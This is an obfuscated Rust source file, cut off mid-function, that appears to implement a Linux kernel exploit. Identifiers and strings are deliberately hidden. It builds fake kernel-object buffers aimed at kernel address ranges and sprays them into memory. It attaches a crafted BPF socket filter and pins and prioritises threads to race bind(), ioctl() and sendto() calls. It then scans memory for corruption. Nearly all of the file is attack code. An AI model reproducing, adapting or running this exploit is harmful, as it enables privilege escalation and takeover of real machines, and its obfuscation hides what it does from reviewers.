#![allow(dead_code)]

use std::sync::atomic::Ordering;

const QWRVN: usize = 0x4c0;
type QAHVB = [u8; QWRVN];

#[inline(always)]
fn gtoy32(wzdxus: usize) -> u64 {
    crate::q7k::f10(wzdxus)
}

#[inline(always)]
fn t46jnp() -> usize {
    gtoy32(3) as usize
}

#[inline(always)]
fn a1l6j8() -> usize {
    gtoy32(2) as usize
}

fn ppki3e(qyrisi: u64) -> u64 {
    (gtoy32(1) & !0xffff_ffff) | (qyrisi & 0xffff_ffff)
}

fn wquqbm(fxjda3: &str) -> Option<u64> {
    let oiyyvf = fxjda3.trim();
    let hxrgso = crate::q7k::f8(crate::s!(KLSQRRLZ));
    let mfdsj2 = crate::q7k::f8(crate::s!(KB3ED6BJ));
    let oiyyvf = oiyyvf.strip_prefix(hxrgso).or_else(|| oiyyvf.strip_prefix(mfdsj2)).unwrap_or(oiyyvf);
    u64::from_str_radix(oiyyvf, 16).ok()
}

fn vtxoyj(hxrgso: &str, qoe4lu: &str) -> Option<u64> {
    let wzdxus = hxrgso.find(qoe4lu)?;
    let h3bs6n = &hxrgso[wzdxus + qoe4lu.len()..];
    let oiyyvf = h3bs6n.split_whitespace().next()?;
    u64::from_str_radix(oiyyvf, 16).ok()
}

fn u7crii(fxjda3: &str) -> bool {
    let xkv5ko = fxjda3.as_bytes();
    if xkv5ko.len() != 36 {
        return false;
    }
    for (wzdxus, s89p6d) in xkv5ko.iter().enumerate() {
        if wzdxus == 8 || wzdxus == 13 || wzdxus == 18 || wzdxus == 23 {
            if *s89p6d != b'-' {
                return false;
            }
        } else if !s89p6d.is_ascii_hexdigit() {
            return false;
        }
    }
    true
}

fn qfihnq(sbpmxd: Option<&String>) -> Option<u64> {
    let fxjda3 = sbpmxd?.trim();
    if fxjda3.is_empty()
        || fxjda3.eq_ignore_ascii_case(crate::q7k::f8(crate::s!(KXZSMUR9)))
        || fxjda3.eq_ignore_ascii_case(crate::q7k::f8(crate::s!(K63J68MN)))
    {
        return None;
    }
    match wquqbm(fxjda3) {
        Some(0) | None => None,
        Some(v) => Some(v),
    }
}

fn u3eizm(oiyyvf: u64) -> bool {
    oiyyvf >= 0xffff_ff80_0000_0000 && oiyyvf < 0xffff_ffc0_0000_0000 && (oiyyvf & 0x3f) == 0
}

fn r5fw1z(yf0n94: u64) -> bool {
    yf0n94 >= 0xffff_ff80_0000_0000 && yf0n94 < 0xffff_ffc0_0000_0000
}

fn jvkzr0(pr9kzt: &mut Vec<u64>, zbbfef: u64, skrhc5: u64) {
    pr9kzt.push(zbbfef);
    pr9kzt.push(skrhc5);
}

fn i36ddk(oiyyvf: &str) -> Option<u64> {
    let vjhc6u = crate::q7k::f8(crate::s!(KHUJSBDS));
    let yf0n94 = crate::q7k::f8(crate::s!(KXKGXR5E));
    let s89p6d = crate::q7k::f8(crate::s!(KNMWSES5));
    let uo92ta = crate::q7k::f8(crate::s!(KAFBB8KR));
    let h3bs6n = crate::q7k::f8(crate::s!(K6GJ97CQ));
    let mut yepwmh: Vec<u64> = Vec::new();
    let mut uyun27 = false;
    for hxrgso in oiyyvf.lines() {
        if hxrgso.contains(vjhc6u) {
            jvkzr0(&mut yepwmh, if hxrgso.contains(yf0n94) { 1 } else { 2 }, 0);
            if hxrgso.contains(s89p6d) {
                jvkzr0(&mut yepwmh, 3, 0);
            }
            uyun27 = true;
            continue;
        }
        if !uyun27 {
            continue;
        }
        if hxrgso.contains(uo92ta) {
            jvkzr0(&mut yepwmh, 5, 0);
            uyun27 = false;
            continue;
        }
        if hxrgso.contains(s89p6d) {
            jvkzr0(&mut yepwmh, 3, 0);
        }
        if let Some(bhaehn) = vtxoyj(hxrgso, h3bs6n) {
            jvkzr0(&mut yepwmh, 4, bhaehn);
        }
    }
    jvkzr0(&mut yepwmh, 6, 0);
    let uqt5oc = crate::q7v::f9(crate::q7v::V0, &yepwmh).ok()?;
    let bhaehn = *uqt5oc.first()?;
    if bhaehn != 0 { Some(bhaehn) } else { None }
}

fn urbm2b(oiyyvf: &str, d7jzx7: u32) -> Option<(u64, u64, u64)> {
    let vjhc6u = crate::q7k::f8(crate::s!(KHUJSBDS));
    let ip78t8 = crate::q7k::f12(crate::s!(KAZG5JZ8), &[&d7jzx7]);
    let uo92ta = crate::q7k::f8(crate::s!(KAFBB8KR));
    let zz03p4 = crate::q7k::f8(crate::s!(KYKMTR88));
    let scthnd = crate::q7k::f8(crate::s!(KCR7Z8XP));
    let gi6l49 = crate::q7k::f8(crate::s!(K2T3ASZD));
    let mut yepwmh: Vec<u64> = Vec::new();
    let mut uyun27 = false;
    for hxrgso in oiyyvf.lines() {
        if hxrgso.contains(vjhc6u) {
            jvkzr0(&mut yepwmh, if hxrgso.contains(&ip78t8) { 1 } else { 2 }, 0);
            uyun27 = true;
            continue;
        }
        if !uyun27 {
            continue;
        }
        if hxrgso.contains(uo92ta) {
            jvkzr0(&mut yepwmh, 6, 0);
            uyun27 = false;
            continue;
        }
        if let Some(v) = vtxoyj(hxrgso, zz03p4) {
            jvkzr0(&mut yepwmh, 3, v);
        }
        if let Some(v) = vtxoyj(hxrgso, scthnd) {
            jvkzr0(&mut yepwmh, 4, v);
        }
        if let Some(v) = vtxoyj(hxrgso, gi6l49) {
            jvkzr0(&mut yepwmh, 5, v);
        }
    }
    jvkzr0(&mut yepwmh, 7, 0);
    let uqt5oc = crate::q7v::f9(crate::q7v::V1, &yepwmh).ok()?;
    if uqt5oc.len() != 4 || uqt5oc[0] == 0 {
        return None;
    }
    Some((uqt5oc[1], uqt5oc[2], uqt5oc[3]))
}

fn tn2iad(d8lcz3: usize, bhaehn: u64) -> [u64; 12] {
    let mut sbpmxd = [0u64; 12];
    if let Ok(uqt5oc) = crate::q7v::f9(d8lcz3, &[bhaehn]) {
        if uqt5oc.len() == 12 {
            sbpmxd.copy_from_slice(&uqt5oc);
        }
    }
    sbpmxd
}

fn lrx8bf(zz03p4: u64, scthnd: u64, gi6l49: u64, edypvl: u64) -> Option<u64> {
    let uqt5oc = crate::q7v::f9(crate::q7v::V4, &[zz03p4, scthnd, gi6l49, edypvl]).ok()?;
    if uqt5oc.len() == 2 && uqt5oc[0] != 0 {
        Some(uqt5oc[1])
    } else {
        None
    }
}

fn shuumw(oiyyvf: &mut [u8], f39y2c: usize, skrhc5: u32) {
    oiyyvf[f39y2c..f39y2c + 4].copy_from_slice(&skrhc5.to_le_bytes());
}

fn sguik5(oiyyvf: &mut [u8], f39y2c: usize, skrhc5: u64) {
    oiyyvf[f39y2c..f39y2c + 8].copy_from_slice(&skrhc5.to_le_bytes());
}

fn mwvm4c(iefxkm: u64, zzmo2y: u64, pet341: u64, xek7mz: u64) -> QAHVB {
    let mut oiyyvf = [0u8; QWRVN];
    shuumw(&mut oiyyvf, 0x80, 0x7fff_ffff);
    sguik5(&mut oiyyvf, 0x2b8, zzmo2y);
    match pet341 {
        0 => {
            sguik5(&mut oiyyvf, 0xd8, iefxkm);
            shuumw(&mut oiyyvf, 0xe8, 0);
            shuumw(&mut oiyyvf, 0x100, 0x7fff_ffff);
            shuumw(&mut oiyyvf, 0x10c, 0x7fff_ffff);
            sguik5(&mut oiyyvf, 0x290, iefxkm | 2);
        }
        1 => {
            sguik5(&mut oiyyvf, 0x28, xek7mz);
            sguik5(&mut oiyyvf, 0xd8, iefxkm);
            shuumw(&mut oiyyvf, 0xe8, 0);
            shuumw(&mut oiyyvf, 0x100, 0x7fff_ffff);
            shuumw(&mut oiyyvf, 0x10c, 0x7fff_ffff);
            shuumw(&mut oiyyvf, 0x148, 0);
        }
        _ => {}
    }
    oiyyvf
}

struct QKOLU {
    ojz0b3: u64,
    iduy2v: u64,
    kukucu: u64,
    sbvzjq: u64,
}

fn yqkaw3(s89p6d: &QKOLU) -> QAHVB {
    let mut oiyyvf = [0u8; QWRVN];
    shuumw(&mut oiyyvf, 0x80, 0x7fff_ffff);
    sguik5(&mut oiyyvf, 0x2b8, s89p6d.ojz0b3);
    sguik5(&mut oiyyvf, 0x28, s89p6d.iduy2v);
    sguik5(&mut oiyyvf, 0x30, s89p6d.kukucu);
    sguik5(&mut oiyyvf, 0xd8, s89p6d.sbvzjq);
    shuumw(&mut oiyyvf, 0xe8, 0);
    shuumw(&mut oiyyvf, 0x100, 0x7fff_ffff);
    shuumw(&mut oiyyvf, 0x10c, 0x7fff_ffff);
    shuumw(&mut oiyyvf, 0x148, 0);
    oiyyvf
}

fn r92eoj(s89p6d: &QKOLU, d9zw62: u64) -> QAHVB {
    let mut oiyyvf = yqkaw3(s89p6d);
    sguik5(&mut oiyyvf, 0x70, d9zw62.wrapping_add(4));
    sguik5(&mut oiyyvf, 0x68, 0);
    sguik5(&mut oiyyvf, 0x20, 0);
    sguik5(&mut oiyyvf, 0x18, 0);
    oiyyvf
}

fn hs9004(s89p6d: &QKOLU, l7kc2p: u64, achf80: u64) -> QAHVB {
    let mut oiyyvf = yqkaw3(s89p6d);
    sguik5(&mut oiyyvf, 0x70, l7kc2p.wrapping_add(gtoy32(15)));
    sguik5(&mut oiyyvf, 0x68, achf80);
    sguik5(&mut oiyyvf, 0x20, l7kc2p.wrapping_add(gtoy32(16)));
    sguik5(&mut oiyyvf, 0x18, achf80);
    oiyyvf
}

fn krxvpj(
    f75ljz: *mut u8,
    _v_fp: u64,
    jd9dqh: u64,
    ad59cm: u64,
    wihshv: u64,
    _v_h2f: u64,
    udddoq: u64,
    _v_fc: u64,
    sfcqke: u64,
    btzapv: u64,
    zen48t: u64,
) {
    let zm036z = gtoy32(6) as usize;
    let a6ryq3 = gtoy32(7) as usize;
    let oshjt9 = gtoy32(8) as usize;
    let h17puj = gtoy32(9) as usize;
    let oc75pe = gtoy32(10) as usize;
    let j3fuug = gtoy32(11) as usize;
    let e8posk = gtoy32(12) as usize;
    let kyyfgj = gtoy32(4) as usize;
    unsafe {
        std::ptr::write_bytes(f75ljz.add(zm036z), 0, kyyfgj - zm036z);
    }
    let oiyyvf = unsafe { std::slice::from_raw_parts_mut(f75ljz, kyyfgj) };
    shuumw(oiyyvf, zm036z + 0xc0, 0);
    sguik5(oiyyvf, zm036z + 0x158, jd9dqh);
    sguik5(oiyyvf, a6ryq3, ad59cm);
    sguik5(oiyyvf, a6ryq3 + 8, wihshv);
    shuumw(oiyyvf, a6ryq3 + 0x10, 0);
    shuumw(oiyyvf, a6ryq3 + 0x14, 0);
    for f39y2c in [oshjt9, h17puj, oc75pe] {
        sguik5(oiyyvf, f39y2c, 0);
        shuumw(oiyyvf, f39y2c + 8, 1);
        shuumw(oiyyvf, f39y2c + 0xc, 0);
    }
    for zbbfef in 0..6 {
        shuumw(oiyyvf, j3fuug + zbbfef * 4, if zbbfef < 2 { 1 } else { 0 });
    }
    shuumw(oiyyvf, e8posk, gtoy32(14) as u32);
    sguik5(oiyyvf, e8posk + 0x28, 0);
    let vvj118 = gtoy32(13);
    sguik5(oiyyvf, e8posk + 0x30, vvj118);
    sguik5(oiyyvf, e8posk + 0x38, vvj118);
    sguik5(oiyyvf, e8posk + 0x40, vvj118);
    sguik5(oiyyvf, e8posk + 0x48, 0);
    sguik5(oiyyvf, e8posk + 0x78, udddoq);
    sguik5(oiyyvf, e8posk + 0x80, sfcqke);
    sguik5(oiyyvf, e8posk + 0x88, btzapv);
    sguik5(oiyyvf, e8posk + 0x90, zen48t);
    std::sync::atomic::fence(Ordering::SeqCst);
}

fn rrev9y(f75ljz: *mut u8, d9zw62: u64, kgtasg: u64) {
    let oiyyvf = unsafe { std::slice::from_raw_parts_mut(f75ljz, gtoy32(4) as usize) };
    let nzn7jk = gtoy32(10) as usize;
    let a6ryq3 = gtoy32(7) as usize;
    sguik5(oiyyvf, nzn7jk, 0);
    shuumw(oiyyvf, nzn7jk + 8, 1);
    shuumw(oiyyvf, nzn7jk + 0xc, 0);
    std::sync::atomic::fence(Ordering::SeqCst);
    sguik5(oiyyvf, a6ryq3, d9zw62.wrapping_sub(8));
    sguik5(oiyyvf, a6ryq3 + 8, kgtasg);
    shuumw(oiyyvf, a6ryq3 + 0x10, 0);
    shuumw(oiyyvf, a6ryq3 + 0x14, 0);
    std::sync::atomic::fence(Ordering::SeqCst);
}

fn h3ar5s(f75ljz: *mut u8, eaybmj: usize, q4gxja: &QAHVB) {
    for wzdxus in 0..a1l6j8() {
        let f39y2c = wzdxus * t46jnp();
        if f39y2c + QWRVN > eaybmj {
            break;
        }
        unsafe {
            std::ptr::copy_nonoverlapping(q4gxja.as_ptr(), f75ljz.add(f39y2c), QWRVN);
        }
    }
    std::sync::atomic::fence(Ordering::SeqCst);
}

#[derive(Clone, Copy)]
struct QOAQE {
    eyhxhs: u8,
    z4xv1m: usize,
    okqk2y: u64,
    aibl7o: u64,
}

fn t7rhqw(q4gxja: &QAHVB, f39y2c: usize) -> u64 {
    let mut xkv5ko = [0u8; 8];
    let uqt5oc = f39y2c % QWRVN;
    xkv5ko.copy_from_slice(&q4gxja[uqt5oc..uqt5oc + 8]);
    u64::from_le_bytes(xkv5ko)
}

fn old29h(f75ljz: *mut u8, q4gxja: &QAHVB, ok7qjf: u8, pr9kzt: &mut Vec<QOAQE>) {
    let cjjm1s = a1l6j8().saturating_mul(t46jnp());
    let mut f39y2c = 0usize;
    while f39y2c + 8 <= cjjm1s {
        let gmgcjh = unsafe { std::ptr::read_volatile(f75ljz.add(f39y2c) as *const u64) };
        let byns9c = t7rhqw(q4gxja, f39y2c);
        if gmgcjh != byns9c {
            pr9kzt.push(QOAQE { eyhxhs: ok7qjf, z4xv1m: f39y2c, okqk2y: gmgcjh, aibl7o: byns9c });
        }
        f39y2c += 8;
    }
}

fn j0zqzc(qmbylv: &[QOAQE]) -> Option<(u8, usize)> {
    let ftu2tb = qmbylv.first()?;
    let ok7qjf = ftu2tb.eyhxhs;
    let edypvl = ftu2tb.z4xv1m / t46jnp();
    if qmbylv.iter().any(|m| m.eyhxhs != ok7qjf || m.z4xv1m / t46jnp() != edypvl) {
        return None;
    }
    Some((ok7qjf, edypvl))
}

fn v8bslc(qmbylv: &[QOAQE], wjlbwq: usize) -> bool {
    qmbylv.iter().any(|m| m.z4xv1m % t46jnp() == wjlbwq && m.okqk2y == 0 && m.aibl7o != 0)
}

#[inline(never)]
fn cosg49(nqgj7g: u64) -> u64 {
    let mut bhaehn = nqgj7g ^ 0x9e37_79b9_7f4a_7c15;
    for _ in 0..4 {
        bhaehn = bhaehn.wrapping_mul(0x5851_f42d_4c95_7f2d).rotate_left(17);
    }
    bhaehn ^ (bhaehn >> 29)
}

#[inline(never)]
fn ffbtqc(bhaehn: u64) -> bool {
    let bhaehn = std::hint::black_box(bhaehn);
    (bhaehn.wrapping_mul(bhaehn.wrapping_add(1)) & 1) == 0
}

#[cfg(target_os = "linux")]
mod m4k9b {
    use super::*;
    use crate::q7k::{X4, X9};
    use std::ffi::c_void;
    use std::sync::atomic::{AtomicBool, AtomicI32, AtomicI64, AtomicU16, AtomicU32, AtomicU64};
    use std::io;
    use std::mem;
    use std::sync::Arc;
    use std::thread;

    type J4K1 = i32;
    type J4K2 = u32;
    type J4K3 = u64;
    type J4K4 = isize;

    const C4K9Q1: J4K1 = 2;
    const C4K9Q2: u16 = 2;
    const C8M2X7: J4K1 = 2;
    const C1W5P3: J4K1 = 1;
    const C6R3V8: J4K1 = 26;
    const C9H4N2: J4K3 = 0x8010_8907;

    const C2T7J5: J4K1 = 0x1;
    const C3T7J6: J4K1 = 0x2;
    const C5M8B1: J4K1 = 0x01;
    const C5M8B2: J4K1 = 0x8000;

    const C4O9U1: i64 = 0;
    const C4O9U2: i64 = 0x1000_0000;

    #[repr(C)]
    #[derive(Clone, Copy)]
    struct R8P2M {
        e0p1k1: u16,
        e0p1k2: u16,
        e0p1k3: u32,
        e0p1k4: [u8; 8],
    }

    #[repr(C)]
    #[derive(Clone, Copy, Debug)]
    struct R8T4S {
        e1p2t1: i64,
        e1p2t2: i64,
    }

    #[repr(C)]
    #[derive(Clone, Copy)]
    struct R8F6L {
        e2p3f1: u16,
        e2p3f2: u8,
        e2p3f3: u8,
        e2p3f4: u32,
    }

    #[repr(C)]
    struct R8F6P {
        e3p4f1: u16,
        e3p4f2: *const R8F6L,
    }

    #[repr(C)]
    #[derive(Default, Clone, Copy)]
    struct R8S2O {
        e4s1a: u32,
        e4s2a: u32,
        e4s3a: u32,
        e4s4a: u32,
        e4s5a: u32,
        e4s6a: u32,
        e4s7a: u32,
        e4s8a: u32,
        e4s9a: u64,
    }

    #[repr(C)]
    #[derive(Default, Clone, Copy)]
    struct R8C2O {
        e5c1a: u32,
        e5c2a: u32,
        e5c3a: u32,
        e5c4a: u32,
        e5c5a: u32,
        e5c6a: u32,
        e5c7a: u32,
        e5c8a: u32,
        e5c9a: u64,
    }

    #[repr(C)]
    #[derive(Default, Clone, Copy)]
    struct R8I2U {
        e6i1a: u32,
        e6i2a: u32,
        e6i3a: u32,
        e6i4a: u32,
        e6i5a: u32,
        e6i6a: u32,
        e6i7a: u32,
        e6i8a: [u32; 3],
        e6i9a: R8S2O,
        e6i10a: R8C2O,
    }

    const _: () = assert!(mem::size_of::<R8I2U>() == 120);

    extern "C" {
        #[link_name = "socket"]
        fn x1l0m2(e7a1: J4K1, e7a2: J4K1, e7a3: J4K1) -> J4K1;
        #[link_name = "bind"]
        fn x1b3n4(e7b1: J4K1, e7b2: *const R8P2M, e7b3: J4K2) -> J4K1;
        #[link_name = "close"]
        fn x1c5s6(e7c1: J4K1) -> J4K1;
        #[link_name = "fcntl"]
        fn x1f7t8(e7d1: J4K1, e7d2: J4K1, ...) -> J4K1;
        #[link_name = "ioctl"]
        fn x1i9t0(e7e1: J4K1, e7e2: J4K3, ...) -> J4K1;
        #[link_name = "setsockopt"]
        fn x2s1o2(e7f1: J4K1, e7f2: J4K1, e7f3: J4K1, e7f4: *const c_void, e7f5: J4K2) -> J4K1;
        #[link_name = "sendto"]
        fn x2s3d4(e7g1: J4K1, e7g2: *const c_void, e7g3: usize, e7g4: J4K1, e7g5: *const R8P2M, e7g6: J4K2) -> J4K4;
        #[link_name = "sched_setaffinity"]
        fn x2a5f6(e7h1: J4K1, e7h2: usize, e7h3: *const u64) -> J4K1;
        #[link_name = "syscall"]
        fn x2y7s8(e7i1: i64, ...) -> i64;
        #[link_name = "mmap"]
        fn x3m9p0(e7j1: *mut c_void, e7j2: usize, e7j3: J4K1, e7j4: J4K1, e7j5: J4K1, e7j6: i64) -> *mut c_void;
        #[link_name = "munmap"]
        fn x3u1p2(e7k1: *mut c_void, e7k2: usize) -> J4K1;
    }

    fn fsos1s() -> i32 {
        io::Error::last_os_error().raw_os_error().unwrap_or(0)
    }

    #[cfg(target_arch = "aarch64")]
    #[inline(always)]
    fn s83ruy() -> u64 {
        let v: u64;
        unsafe {
            core::arch::asm!("mrs {}, cntvct_el0", out(reg) v, options(nomem, nostack, preserves_flags));
        }
        v
    }

    #[cfg(target_arch = "aarch64")]
    fn zda7y8() -> u64 {
        let v: u64;
        unsafe {
            core::arch::asm!("mrs {}, cntfrq_el0", out(reg) v, options(nomem, nostack, preserves_flags));
        }
        v
    }

    #[cfg(not(target_arch = "aarch64"))]
    fn s83ruy() -> u64 {
        use std::sync::OnceLock;
        use std::time::Instant;
        static Z: OnceLock<Instant> = OnceLock::new();
        Z.get_or_init(Instant::now).elapsed().as_nanos() as u64
    }

    #[cfg(not(target_arch = "aarch64"))]
    fn zda7y8() -> u64 {
        1_000_000_000
    }

    #[inline(always)]
    fn yux7ti(wm2q4y: i64) -> i64 {
        (wm2q4y as i128 * zda7y8() as i128 / 1_000_000_000i128) as i64
    }

    #[inline(always)]
    fn vjvwpk(s89p6d: u64) -> u64 {
        (s89p6d as u128 * 1_000_000_000u128 / zda7y8() as u128) as u64
    }

    #[inline(always)]
    fn k9g78k(oiyyvf: i64) {
        while (s83ruy() as i64) < oiyyvf {
            core::hint::spin_loop();
        }
    }

    fn u6zdaf(ylt0mr: usize) {
        let qmbylv: u64 = 1u64 << ylt0mr;
        let h3bs6n = unsafe { x2a5f6(0, 8, &qmbylv) };
        if h3bs6n < 0 {
            crate::q7k::f14(crate::s!(K2VNZKKM), &[&ylt0mr, &fsos1s()]);
        }
        // Raise this thread's nice priority as far as RLIMIT_NICE allows.
        let _ = unsafe { x2y7s8(140, 0i64, 0i64, -20i64) };
    }

    fn pn24qi(a0vzpp: u16) -> R8P2M {
        R8P2M {
            e0p1k1: C4K9Q2,
            e0p1k2: a0vzpp.to_be(),
            e0p1k3: u32::from_ne_bytes([127, 0, 0, 1]),
            e0p1k4: [0; 8],
        }
    }

    fn ulfk7p() -> J4K1 {
        unsafe { x1l0m2(C4K9Q1, C8M2X7, 0) }
    }

    fn rmhwt7(w3mv0z: J4K1, vjkz2r: usize) -> io::Result<()> {
        let mut dhycr9: Vec<R8F6L> = Vec::with_capacity(vjkz2r * 3 + 1);
        for _ in 0..vjkz2r {
            dhycr9.push(R8F6L { e2p3f1: 0x00, e2p3f2: 0, e2p3f3: 0, e2p3f4: 8 });
            dhycr9.push(R8F6L { e2p3f1: 0x01, e2p3f2: 0, e2p3f3: 0, e2p3f4: 2 });
            dhycr9.push(R8F6L { e2p3f1: 0x20, e2p3f2: 0, e2p3f3: 0, e2p3f4: 0xffff_f00c });
        }
        dhycr9.push(R8F6L { e2p3f1: 0x06, e2p3f2: 0, e2p3f3: 0, e2p3f4: 0xffff_ffff });
        let c0nw3a = R8F6P { e3p4f1: dhycr9.len() as u16, e3p4f2: dhycr9.as_ptr() };
        let h3bs6n = unsafe {
            x2s1o2(
                w3mv0z,
                C1W5P3,
                C6R3V8,
                &c0nw3a as *const _ as *const c_void,
                mem::size_of::<R8F6P>() as u32,
            )
        };
        if h3bs6n < 0 { Err(io::Error::last_os_error()) } else { Ok(()) }
    }

    struct QTQCG {
        c6aha8: AtomicU64,
        b401f5: AtomicU64,
        x7ud3u: AtomicI32,
        sbvzjq: [AtomicI64; 6],
        x6jjtb: [AtomicI64; 6],
        wvsjs4: [AtomicI64; 6],
        ad7liy: [AtomicI32; 6],
        ftgp3j: [AtomicI32; 6],
        dso5v3: [AtomicU64; 6],
        ir3cir: AtomicI32,
        ylgfr6: AtomicI64,
        og66al: AtomicU16,
        e43fkr: AtomicU64,
        vhrrgd: AtomicI64,
        hrxs8e: AtomicI64,
        ops2it: AtomicI32,
        spo67j: AtomicU64,
        o8jra2: AtomicBool,
        ag4azq: [AtomicU32; 6],
        vvidvd: AtomicU32,
        mhex8a: AtomicBool,
        cftn6b: AtomicBool,
        nlf4ih: AtomicBool,
        ffxufx: AtomicI32,
        igm12t: AtomicI32,
        jae6s6: AtomicI32,
        wdovtn: AtomicI32,
        zw3rad: AtomicI64,
        ef25hq: AtomicI64,
        cmzlme: AtomicI64,
        fe7joq: AtomicI64,
        w54dtv: AtomicI64,
        h324bk: AtomicI64,
        v9jams: AtomicI64,
        i6k8qm: AtomicI64,
        ahtad3: AtomicU32,
        sbn30j: AtomicI32,
        vx9qcw: AtomicI32,
    }

    fn o9y8ql(i0q1nu: Arc<QTQCG>, ylt0mr: usize) {
        u6zdaf(ylt0mr);
        i0q1nu.ag4azq[ylt0mr].store(1, Ordering::Relaxed);
        let mut ms20y2 = 0u64;
        loop {
            if i0q1nu.o8jra2.load(Ordering::Relaxed) {
                break;
            }
            let dffbtu = i0q1nu.c6aha8.load(Ordering::Acquire);
            if dffbtu == ms20y2 {
                core::hint::spin_loop();
                continue;
            }
            ms20y2 = dffbtu;
            i0q1nu.ag4azq[ylt0mr].store(2, Ordering::Relaxed);
            let iefxkm = i0q1nu.sbvzjq[ylt0mr].load(Ordering::Relaxed);
            let w3mv0z = i0q1nu.x7ud3u.load(Ordering::Relaxed);
            while (s83ruy() as i64) < iefxkm {
                if i0q1nu.c6aha8.load(Ordering::Acquire) != dffbtu {
                    break;
                }
                core::hint::spin_loop();
            }
            let pz66qg = s83ruy() as i64;
            if i0q1nu.c6aha8.load(Ordering::Acquire) != dffbtu {
                continue;
            }
            i0q1nu.ag4azq[ylt0mr].store(3, Ordering::Relaxed);
            let (h3bs6n, uo92ta) = if ylt0mr == 1 {
                let sbpmxd = pn24qi(gtoy32(0) as u16);
                let h3bs6n = unsafe { x1b3n4(w3mv0z, &sbpmxd, mem::size_of::<R8P2M>() as u32) };
                let uo92ta = if h3bs6n < 0 { fsos1s() } else { 0 };
                (h3bs6n, uo92ta)
            } else {
                let mut uiwq89 = R8T4S { e1p2t1: -99, e1p2t2: -99 };
                let h3bs6n = unsafe { x1i9t0(w3mv0z, C9H4N2, &mut uiwq89) };
                let uo92ta = if h3bs6n < 0 { fsos1s() } else { 0 };
                (h3bs6n, uo92ta)
            };
            let r1f81k = s83ruy() as i64;
            i0q1nu.x6jjtb[ylt0mr].store(pz66qg, Ordering::Relaxed);
            i0q1nu.wvsjs4[ylt0mr].store(r1f81k, Ordering::Relaxed);
            i0q1nu.ad7liy[ylt0mr].store(h3bs6n, Ordering::Relaxed);
            i0q1nu.ftgp3j[ylt0mr].store(uo92ta, Ordering::Relaxed);
            i0q1nu.dso5v3[ylt0mr].store(dffbtu, Ordering::Release);
            i0q1nu.ag4azq[ylt0mr].store(4, Ordering::Relaxed);
        }
    }

    fn heu0sx(i0q1nu: Arc<QTQCG>) {
        u6zdaf(5);
        let apeqyw = unsafe { x2y7s8(gtoy32(27) as i64) } as u32;
        i0q1nu.vvidvd.store(apeqyw, Ordering::Release);
        i0q1nu.ag4azq[5].store(1, Ordering::Relaxed);
        let njgmzr = gtoy32(5) as usize;
        let mut dme8fk = vec![0u8; njgmzr];
        if njgmzr >= 12 {
            dme8fk[0] = 12;
            dme8fk[1] = 0;
            dme8fk[2] = 1;
            dme8fk[3] = 0;
        }
        let mut wzdxus = 12usize;
        while wzdxus + 4 <= njgmzr {
            dme8fk[wzdxus] = 4;
            dme8fk[wzdxus + 1] = 0;
            dme8fk[wzdxus + 2] = 1;
            dme8fk[wzdxus + 3] = 0;
            wzdxus += 4;
        }
        let mut e16kp2 = 0u64;
        let mut cidn7g = 0u64;
        let mut qw7xz3 = 0u32;
        loop {
            if i0q1nu.o8jra2.load(Ordering::Relaxed) {
                break;
            }
            if i0q1nu.mhex8a.load(Ordering::Relaxed) && !i0q1nu.nlf4ih.load(Ordering::Acquire) {
                qw7xz3 = qw7xz3.wrapping_add(1);
                if qw7xz3 & 0x3ff == 0 {
                    o3o7k1(&i0q1nu);
                }
            }
            let dffbtu = i0q1nu.c6aha8.load(Ordering::Acquire);
            if dffbtu != e16kp2 {
                e16kp2 = dffbtu;
                i0q1nu.ag4azq[5].store(2, Ordering::Relaxed);
                let iefxkm = i0q1nu.sbvzjq[5].load(Ordering::Relaxed);
                let w3mv0z = i0q1nu.x7ud3u.load(Ordering::Relaxed);
                while (s83ruy() as i64) < iefxkm {
                    if i0q1nu.c6aha8.load(Ordering::Acquire) != dffbtu {
                        break;
                    }
                    core::hint::spin_loop();
                }
                let pz66qg = s83ruy() as i64;
                if i0q1nu.c6aha8.load(Ordering::Acquire) != dffbtu {
                    continue;
                }
                i0q1nu.ag4azq[5].store(3, Ordering::Relaxed);
                let mut uiwq89 = R8T4S { e1p2t1: -99, e1p2t2: -99 };
                let h3bs6n = unsafe { x1i9t0(w3mv0z, C9H4N2, &mut uiwq89) };
                let uo92ta = if h3bs6n < 0 { fsos1s() } else { 0 };
                let r1f81k = s83ruy() as i64;
                i0q1nu.x6jjtb[5].store(pz66qg, Ordering::Relaxed);
                i0q1nu.wvsjs4[5].store(r1f81k, Ordering::Relaxed);
                i0q1nu.ad7liy[5].store(h3bs6n, Ordering::Relaxed);
                i0q1nu.ftgp3j[5].store(uo92ta, Ordering::Relaxed);
                i0q1nu.dso5v3[5].store(dffbtu, Ordering::Release);
                i0q1nu.ag4azq[5].store(4, Ordering::Relaxed);
                continue;
            }
            let dfr87n = i0q1nu.b401f5.load(Ordering::Acquire);
            if dfr87n != cidn7g {
                cidn7g = dfr87n;
                i0q1nu.ag4azq[5].store(5, Ordering::Relaxed);
                let iefxkm = i0q1nu.ylgfr6.load(Ordering::Relaxed);
                let a0vzpp = i0q1nu.og66al.load(Ordering::Relaxed);
                let gfxrtl = i0q1nu.ir3cir.load(Ordering::Relaxed);
                let abjt9v = i0q1nu.e43fkr.load(Ordering::Relaxed);
                if njgmzr >= 12 {
                    dme8fk[4..12].copy_from_slice(&abjt9v.to_be_bytes());
                }
                let sbpmxd = pn24qi(a0vzpp);
                if (s83ruy() as i64) < iefxkm {
                    while (s83ruy() as i64) < iefxkm {
                        if i0q1nu.b401f5.load(Ordering::Acquire) != dfr87n
                            || i0q1nu.c6aha8.load(Ordering::Acquire) != e16kp2
                        {
                            break;
                        }
                        core::hint::spin_loop();
                    }
                }
                let pz66qg = s83ruy() as i64;
                if i0q1nu.b401f5.load(Ordering::Acquire) != dfr87n
                    || i0q1nu.c6aha8.load(Ordering::Acquire) != e16kp2
                {
                    continue;
                }
                i0q1nu.ag4azq[5].store(6, Ordering::Relaxed);
                let h3bs6n = unsafe {
                    x2s3d4(
                        gfxrtl,
                        dme8fk.as_ptr() as *const c_void,
                        njgmzr,
                        0,
                        &sbpmxd,
                        mem::size_of::<R8P2M>() as u32,
                    )
                };
                let r1f81k = s83ruy() as i64;
                i0q1nu.vhrrgd.store(pz66qg, Ordering::Relaxed);
                i0q1nu.hrxs8e.store(r1f81k, Ordering::Relaxed);
                i0q1nu.ops2it.store(h3bs6n as i32, Ordering::Relaxed);
                o3o7k1(&i0q1nu);
                i0q1nu.spo67j.store(dfr87n, Ordering::Release);
                i0q1nu.ag4azq[5].store(7, Ordering::Relaxed);
                continue;
            }
            core::hint::spin_loop();
        }
    }

    fn iq2v8r(i0q1nu: &QTQCG, dffbtu: u64) -> u32 {
